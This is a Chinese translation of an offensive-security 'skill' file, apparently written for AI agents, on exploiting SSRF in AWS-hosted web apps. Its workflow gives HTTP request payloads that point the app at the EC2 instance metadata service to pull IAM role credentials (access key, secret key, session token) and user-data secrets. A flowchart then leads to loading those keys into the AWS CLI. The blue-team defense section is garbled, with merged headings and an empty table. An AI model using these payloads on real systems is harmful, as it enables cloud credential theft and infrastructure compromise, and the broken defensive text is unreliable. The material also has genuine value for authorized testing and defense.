---
name: aws-metadata-ssrf
title: AWS IMDS SSRF 利用
description: 利用托管在 AWS EC2 实例上的应用中的服务端请求伪造（SSRF）漏洞，从实例元数据服务（IMDS）提取 IAM 凭据与 User Data。本技能涵盖绕过基础过滤器访问 IMDSv1 的技术，以及 IMDSv2 的概念。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [ssrf, aws, imds, metadata, cloud-security, ec2, iam]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-metadata-ssrf/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AWS IMDS SSRF 利用

## 使用场景
- 在对托管于 AWS EC2 或 ECS 上、存在 SSRF 漏洞的 Web 应用进行渗透测试时。
- 用于通过 IAM 凭据窃取，将 Web 漏洞升级为 AWS 云基础设施失陷，以证明影响。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别 SSRF

```http
# 概念：测试目标应用是否存在 SSRF GET /fetch_url?url=http://example.com HTTP/1.1
Host: target.app
```

### 阶段 2：查询 AWS IMDSv1

```http
# GET /fetch_url?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: target.app
```

### 阶段 3：提取 IAM 角色与凭据

```http
# GET /fetch_url?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1

# GET /fetch_url?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/WebServerRole HTTP/1.1
```
*（响应中将包含一个 JSON 对象，内含 `AccessKeyId`、`SecretAccessKey` 与 `Token`）*

### 阶段 4：访问 User Data

```http
# # GET /fetch_url?url=http://169.254.169.254/latest/user-data HTTP/1.1
```
*（User Data 通常包含敏感的初始化脚本、数据库密码或 API 密钥）。*

#### 决策点 🔀
```mermaid
flowchart TD
    A[Send IMDS Payload ] --> B{Response 200 OK? }
    B -->|Yes| C[Extract Data ]
    B -->|No/401| D[IMDSv2 Enforced? ]
    C --> E[Configure AWS CLI ]
```

## 🔵 蓝队检测与防御
- **迁移到 IMDSv2**：**网络限制**：**最小权限 IAM**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
AWS 元数据 SSRF — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AWS Docs：[Instance Metadata Service](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html)
- Rhino Security Labs：[AWS IAM Privilege Escalation](https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-metadata-ssrf/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
